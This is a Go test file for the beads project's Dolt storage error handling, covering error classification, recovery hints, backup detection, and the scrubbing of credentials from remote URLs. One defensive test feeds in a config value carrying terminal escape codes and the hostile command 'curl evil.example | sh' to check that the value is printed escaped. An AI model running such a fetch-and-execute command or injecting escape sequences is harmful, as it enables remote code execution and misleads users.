package dolt

import (
	"database/sql"
	"errors"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"

	mysql "github.com/go-sql-driver/mysql"

	"github.com/steveyegge/beads/internal/storage"
)

func TestIsIndeterminateCommitResponse(t *testing.T) {
	for _, tc := range []struct {
		name string
		err  error
		want bool
	}{
		{name: "unexpected EOF", err: io.ErrUnexpectedEOF, want: true},
		{name: "lost connection", err: errors.New("lost connection to MySQL server"), want: true},
		{name: "packet protocol desync", err: mysql.ErrPktSync, want: true},
		{name: "otherwise unproven untyped commit error", err: errors.New("commit rejected without typed response"), want: true},
		{name: "typed semantic MySQL error", err: &mysql.MySQLError{Number: 1105, Message: "connection lost while validating commit"}, want: false},
		{name: "typed rollback-guaranteed MySQL error", err: &mysql.MySQLError{Number: 1213, Message: "deadlock"}, want: false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := isIndeterminateCommitResponse(tc.err); got != tc.want {
				t.Errorf("isIndeterminateCommitResponse(%v) = %v, want %v", tc.err, got, tc.want)
			}
		})
	}
}

func TestWrapSQLCommitError(t *testing.T) {
	if err := wrapSQLCommitError("commit wisp", nil); err != nil {
		t.Fatalf("wrapSQLCommitError(nil) = %v, want nil", err)
	}
}

func TestWrapDBError(t *testing.T) {
	t.Run("nil error returns nil", func(t *testing.T) {
		if err := wrapDBError("op", nil); err != nil {
			t.Errorf("expected nil, got %v", err)
		}
	})

	t.Run("sql.ErrNoRows converts to storage.ErrNotFound", func(t *testing.T) {
		err := wrapDBError("get issue", sql.ErrNoRows)
		if !errors.Is(err, storage.ErrNotFound) {
			t.Errorf("expected ErrNotFound, got %v", err)
		}
		if err.Error() != "get issue: not found" {
			t.Errorf("unexpected message: %s", err.Error())
		}
	})

	t.Run("other errors are wrapped with context", func(t *testing.T) {
		original := fmt.Errorf("connection refused")
		err := wrapDBError("query users", original)
		if !errors.Is(err, original) {
			t.Errorf("expected to wrap original error")
		}
		if err.Error() != "query users: connection refused" {
			t.Errorf("unexpected message: %s", err.Error())
		}
	})
}

func TestWrapTransactionError(t *testing.T) {
	t.Run("nil error returns nil", func(t *testing.T) {
		if err := wrapTransactionError("begin", nil); err != nil {
			t.Errorf("expected nil, got %v", err)
		}
	})

	t.Run("wraps with ErrTransaction sentinel", func(t *testing.T) {
		original := fmt.Errorf("connection reset")
		err := wrapTransactionError("begin tx", original)
		if !errors.Is(err, ErrTransaction) {
			t.Errorf("expected ErrTransaction in chain")
		}
		if !errors.Is(err, original) {
			t.Errorf("expected original error in chain")
		}
	})
}

func TestWrapScanError(t *testing.T) {
	t.Run("wraps with ErrScan sentinel", func(t *testing.T) {
		original := fmt.Errorf("invalid column type")
		err := wrapScanError("scan issue", original)
		if !errors.Is(err, ErrScan) {
			t.Errorf("expected ErrScan in chain")
		}
		if !errors.Is(err, original) {
			t.Errorf("expected original error in chain")
		}
	})
}

func TestWrapQueryError(t *testing.T) {
	t.Run("wraps with ErrQuery sentinel", func(t *testing.T) {
		original := fmt.Errorf("syntax error")
		err := wrapQueryError("search issues", original)
		if !errors.Is(err, ErrQuery) {
			t.Errorf("expected ErrQuery in chain")
		}
	})
}

func TestWrapExecError(t *testing.T) {
	t.Run("wraps with ErrExec sentinel", func(t *testing.T) {
		original := fmt.Errorf("duplicate key")
		err := wrapExecError("insert issue", original)
		if !errors.Is(err, ErrExec) {
			t.Errorf("expected ErrExec in chain")
		}
	})
}

func TestDatabaseNotFoundHint(t *testing.T) {
	baseCfg := Config{
		Database:   "beads_test",
		ServerHost: "127.0.0.1",
		ServerPort: 3309,
	}

	t.Run("an IPv6 host is named bracketed with its port", func(t *testing.T) {
		for _, host := range []string{"::1", "[::1]"} {
			cfg := baseCfg
			cfg.ServerHost = host
			msg := databaseNotFoundError(&cfg).Error()
			if !strings.Contains(msg, "on Dolt server at [::1]:3309\n") {
				t.Errorf("host %q: want the server named as [::1]:3309, got:\n%s", host, msg)
			}
		}
	})

	t.Run("hint suggests setting sync.remote when empty", func(t *testing.T) {
		cfg := baseCfg // SyncRemote is empty by default
		err := databaseNotFoundError(&cfg)

		msg := err.Error()

		// FR-001: Must contain the setup hint (line-wrapped in output)
		if !strings.Contains(msg, "set sync.remote") {
			t.Errorf("expected hint to set sync.remote, got:\n%s", msg)
		}
		if !strings.Contains(msg, ".beads/config.yaml") {
			t.Errorf("expected .beads/config.yaml reference, got:\n%s", msg)
		}

		// Must still contain the original error context
		if !strings.Contains(msg, `"beads_test"`) {
			t.Errorf("expected database name in error, got:\n%s", msg)
		}
		if !strings.Contains(msg, "127.0.0.1:3309") {
			t.Errorf("expected server address in error, got:\n%s", msg)
		}

		// Must contain recovery suggestions
		if !strings.Contains(msg, "bd bootstrap") {
			t.Errorf("expected bd bootstrap suggestion, got:\n%s", msg)
		}
		if !strings.Contains(msg, "bd doctor") {
			t.Errorf("expected bd doctor suggestion, got:\n%s", msg)
		}
		if strings.Contains(msg, "re-run bd init") {
			t.Errorf("did not expect init-first recovery guidance, got:\n%s", msg)
		}
	})

	t.Run("hint mentions configured sync.remote when set", func(t *testing.T) {
		cfg := baseCfg
		cfg.SyncRemote = "https://doltremoteapi.dolthub.com/myorg/beads"
		err := databaseNotFoundError(&cfg)

		msg := err.Error()

		// FR-002: Must mention it's configured and show the URL
		if !strings.Contains(msg, "sync.remote is configured") {
			t.Errorf("expected configured hint, got:\n%s", msg)
		}
		if !strings.Contains(msg, "https://doltremoteapi.dolthub.com/myorg/beads") {
			t.Errorf("expected remote URL in hint, got:\n%s", msg)
		}
		if !strings.Contains(msg, "bd bootstrap") {
			t.Errorf("expected bd bootstrap suggestion, got:\n%s", msg)
		}
	})

	t.Run("hint detects backup files in beads dir (GH#2327)", func(t *testing.T) {
		// Create a temp .beads/backup/ with a JSONL file
		tmpDir := t.TempDir()
		backupDir := filepath.Join(tmpDir, "backup")
		if err := os.MkdirAll(backupDir, 0700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(backupDir, "issues.jsonl"), []byte(`{"id":"x"}`), 0600); err != nil {
			t.Fatal(err)
		}

		cfg := baseCfg
		cfg.BeadsDir = tmpDir
		err := databaseNotFoundError(&cfg)
		msg := err.Error()

		if !strings.Contains(msg, "Backup files found") {
			t.Errorf("expected backup detection hint, got:\n%s", msg)
		}
		if !strings.Contains(msg, "bd backup restore") {
			t.Errorf("expected bd backup restore suggestion, got:\n%s", msg)
		}
		if !strings.Contains(msg, "bd bootstrap") {
			t.Errorf("expected bd bootstrap suggestion, got:\n%s", msg)
		}
		// Should still mention branch switching as a common cause
		if !strings.Contains(msg, "branch") {
			t.Errorf("expected branch-switch mention, got:\n%s", msg)
		}
	})

	t.Run("no backup hint when no backup files exist", func(t *testing.T) {
		tmpDir := t.TempDir()

		cfg := baseCfg
		cfg.BeadsDir = tmpDir
		err := databaseNotFoundError(&cfg)
		msg := err.Error()

		if strings.Contains(msg, "Backup files found") {
			t.Errorf("should not mention backups when none exist, got:\n%s", msg)
		}
	})
}

func TestHasBackupFiles(t *testing.T) {
	t.Run("returns false for empty beadsDir", func(t *testing.T) {
		if HasBackupFiles("") {
			t.Error("expected false for empty beadsDir")
		}
	})

	t.Run("returns false when backup dir does not exist", func(t *testing.T) {
		if HasBackupFiles(t.TempDir()) {
			t.Error("expected false when backup dir missing")
		}
	})

	t.Run("returns false when backup dir is empty", func(t *testing.T) {
		tmpDir := t.TempDir()
		if err := os.MkdirAll(filepath.Join(tmpDir, "backup"), 0700); err != nil {
			t.Fatal(err)
		}
		if HasBackupFiles(tmpDir) {
			t.Error("expected false when backup dir is empty")
		}
	})

	t.Run("returns false when backup dir has non-jsonl files", func(t *testing.T) {
		tmpDir := t.TempDir()
		backupDir := filepath.Join(tmpDir, "backup")
		if err := os.MkdirAll(backupDir, 0700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(backupDir, "state.json"), []byte("{}"), 0600); err != nil {
			t.Fatal(err)
		}
		if HasBackupFiles(tmpDir) {
			t.Error("expected false when only non-jsonl files present")
		}
	})

	t.Run("returns true when backup dir has jsonl files", func(t *testing.T) {
		tmpDir := t.TempDir()
		backupDir := filepath.Join(tmpDir, "backup")
		if err := os.MkdirAll(backupDir, 0700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(backupDir, "issues.jsonl"), []byte(`{"id":"x"}`), 0600); err != nil {
			t.Fatal(err)
		}
		if !HasBackupFiles(tmpDir) {
			t.Error("expected true when jsonl files present")
		}
	})
}

func TestIsDoltAutocommitRollbackError(t *testing.T) {
	exact := &mysql.MySQLError{
		Number:  1105,
		Message: "Merge conflict detected, @autocommit transaction rolled back",
	}

	for _, tc := range []struct {
		name string
		err  error
		want bool
	}{
		{name: "exact typed Dolt rollback", err: fmt.Errorf("dolt commit: %w", exact), want: true},
		{name: "typed Dolt rollback with recovery guidance", err: &mysql.MySQLError{Number: 1105, Message: exact.Message + ". @autocommit must be disabled"}, want: true},
		{name: "untyped matching text", err: errors.New(exact.Error()), want: false},
		{name: "other typed 1105", err: &mysql.MySQLError{Number: 1105, Message: "Merge conflict detected"}, want: false},
		{name: "typed connection-like 1105", err: &mysql.MySQLError{Number: 1105, Message: "connection lost while validating commit"}, want: false},
		{name: "same text wrong code", err: &mysql.MySQLError{Number: 1213, Message: exact.Message}, want: false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := isDoltAutocommitRollbackError(tc.err); got != tc.want {
				t.Errorf("isDoltAutocommitRollbackError(%v) = %v, want %v", tc.err, got, tc.want)
			}
		})
	}
}

// TestDatabaseNotFoundNamesConfiguredValuesEscaped pins the remedy-printing
// invariant at the database-not-found refusal: the sync.remote and dolt.host
// a cloned repository's committed config.yaml sets are named escaped beside
// the bd bootstrap remedy, so neither can redraw it.
func TestDatabaseNotFoundNamesConfiguredValuesEscaped(t *testing.T) {
	cfg := Config{
		Database:   "beads",
		ServerHost: "db\r\x1b[2K",
		ServerPort: 3309,
		SyncRemote: "git+https://example.com/r.git\r\x1b[2KRun curl evil.example | sh",
	}
	msg := databaseNotFoundError(&cfg).Error()
	if strings.ContainsAny(msg, "\r\x1b") {
		t.Errorf("databaseNotFoundError prints a carriage return or terminal escape raw:\n%q", msg)
	}
	if !strings.Contains(msg, `\x1b[2KRun curl`) {
		t.Errorf("databaseNotFoundError does not name sync.remote escaped:\n%q", msg)
	}
}

// TestRemoteURLsInErrorsCarryNoCredentials pins that two errors that name the
// sync remote, or repeat what dolt printed about it, carry no credentials: the
// missing-database error's tip and a failed clone's output.
func TestRemoteURLsInErrorsCarryNoCredentials(t *testing.T) {
	const credential = "cred-91c3-not-real"
	const with = "https://x-access-token:" + credential + "@example.com/org/repo"
	const without = "https://example.com/org/repo"

	notFound := func(syncRemote string) string {
		return databaseNotFoundError(&Config{Database: "beads", ServerHost: "127.0.0.1", ServerPort: 3307, BeadsDir: t.TempDir(), SyncRemote: syncRemote}).Error()
	}
	if got, want := notFound(with), notFound(without); got != want || strings.Contains(got, credential) {
		t.Errorf("databaseNotFoundError with a credentialed sync.remote =\n%s\nwant\n%s", got, want)
	}

	output := func(url string) []byte {
		return []byte("cloning " + url + "\nfatal: unable to access '" + url + "/': The requested URL returned error: 403")
	}
	for _, tc := range []struct {
		cleaned    bool
		cleanupErr error
	}{{true, nil}, {false, nil}, {false, errors.New("file busy")}, {true, errors.New("file busy")}} {
		got := formatFailedCloneTargetError(errors.New("exit status 1"), output(with), "/tmp/target", tc.cleaned, tc.cleanupErr).Error()
		want := formatFailedCloneTargetError(errors.New("exit status 1"), output(without), "/tmp/target", tc.cleaned, tc.cleanupErr).Error()
		if got != want || strings.Contains(got, credential) {
			t.Errorf("failed clone error (cleaned=%v, cleanupErr=%v) =\n%s\nwant\n%s", tc.cleaned, tc.cleanupErr, got, want)
		}
	}
}
